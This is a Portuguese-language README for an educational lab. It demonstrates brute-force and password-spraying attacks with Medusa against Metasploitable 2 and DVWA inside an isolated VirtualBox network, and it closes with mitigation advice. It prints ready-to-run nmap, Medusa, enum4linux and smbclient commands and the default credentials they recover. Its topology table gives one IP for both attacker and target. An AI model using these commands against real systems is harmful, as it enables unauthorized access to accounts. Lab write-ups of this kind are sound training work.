# lab-medusa-brute-force
# Simulação de Ataques de Força Bruta com Kali Linux e Medusa

Projeto prático desenvolvido para demonstrar cenários de ataque de força bruta e *password spraying* em ambiente controlado, utilizando **Kali Linux**, **Medusa**, **Metasploitable 2** e **DVWA**, com foco em validação de acessos e medidas de prevenção.

> **Aviso Ético:** Todos os testes foram executados exclusivamente em laboratório local isolado (rede *Host-Only* no VirtualBox). As técnicas aqui documentadas têm fins estritamente educacionais e de defesa cibernética.

---

## Topologia do Ambiente

| Máquina Virtual | Sistema Operacional | IP (Rede Host-Only) | Função |
| :--- | :--- | :--- | :--- |
| **Atacante** | Kali Linux | `192.168.0.15` | Reconhecimento e execução dos ataques |
| **Alvo** | Metasploitable 2 | `192.168.0.15` | Serviços vulneráveis (FTP, DVWA, SMB) |

* **Configuração de Rede:** Adaptador *Host-Only* (`vboxnet0`) no VirtualBox, garantindo isolamento total da rede externa.

---

## Ferramentas Utilizadas

* **VirtualBox** — virtualização e rede interna isolada
* **Nmap** — enumeração de portas e serviços
* **Medusa** — ataques de força bruta e *password spraying*
* **enum4linux** — enumeração de usuários SMB
* **ftp / smbclient** — validação manual das credenciais obtidas

---

## 1. Reconhecimento e Wordlists

Varredura inicial dos serviços alvo:

```bash
nmap -sV -p 21,80,139,445 192.168.0.15
```

As wordlists utilizadas estão disponíveis na pasta `/wordlists`:
* `users.txt`: usuários comuns e padrões do ambiente.
* `passwords.txt`: senhas fracas e comuns para simulação.

![Scan Nmap](images/01-nmap-scan.png)

---

## 2. Cenários de Ataque Executados

### A. Força Bruta em FTP (Porta 21)

```bash
medusa -h 192.168.0.15 -U wordlists/users.txt -P wordlists/passwords.txt -M ftp -t 4 -v 4
```

* **Resultado:** Credencial identificada (`msfadmin` / `msfadmin`).
* **Validação:**

```bash
ftp 192.168.0.15
```

![FTP Brute Force](images/02-ftp-brute-force.png)

---

### B. Automação em Formulário Web (DVWA)

Com o DVWA em nível de segurança **Low** e o cookie `PHPSESSID` capturado pelo navegador (`F12 → Storage/Application → Cookies`):

```bash
medusa -h 192.168.0.15 -u admin -P wordlists/passwords.txt -M web-form \
  -m FORM:"dvwa/vulnerabilities/brute/?username=^USER^&password=^PASS^&Login=Login" \
  -m DENY-SIGNAL:"Username and/or password incorrect." \
  -m FORM-DATA:"get" \
  -m COOKIE:"PHPSESSID=SEU_COOKIE_AQUI; security=low"
```

* **Resultado:** Senha `password` encontrada para o usuário `admin`.
* **Validação:** Login realizado com sucesso na interface web do DVWA.

![DVWA Brute Force](images/03-dvwa-web-form.png)

---

### C. Enumeração e Password Spraying em SMB (Porta 445)

Enumeração de usuários válidos:

```bash
enum4linux -U 192.168.0.15 | grep "user:"
```

Teste de uma única senha comum contra vários usuários (*Password Spraying*):

```bash
medusa -h 192.168.0.15 -U wordlists/users.txt -p "msfadmin" -M smbnt -t 2
```

* **Validação:**

```bash
smbclient -L //192.168.0.15 -U msfadmin
```

![SMB Password Spraying](images/04-smb-password-spraying.png)

---

## 3. Recomendações de Mitigação

* **FTP:** Substituir por **SFTP** ou **FTPS**, desativar login anônimo e implementar bloqueio automático de IP (ex: `fail2ban`).
* **Aplicações Web:** Aplicar **Rate Limiting**, **CAPTCHA** após falhas consecutivas, tokens anti-CSRF e armazenamento de senhas com `bcrypt` ou `Argon2`.
* **SMB:** Desabilitar **SMBv1** e sessões nulas (*null sessions*) para impedir enumeração de usuários.
* **Defesa Geral:** Políticas de senhas fortes e **Autenticação Multifator (MFA)** em todos os serviços críticos.

---

## 4. Aprendizados

Este laboratório reforçou na prática como senhas fracas e serviços sem limite de tentativas tornam o acesso não autorizado rápido e previsível, destacando a importância de combinar *hardening* de rede, monitoramento de logs e MFA.
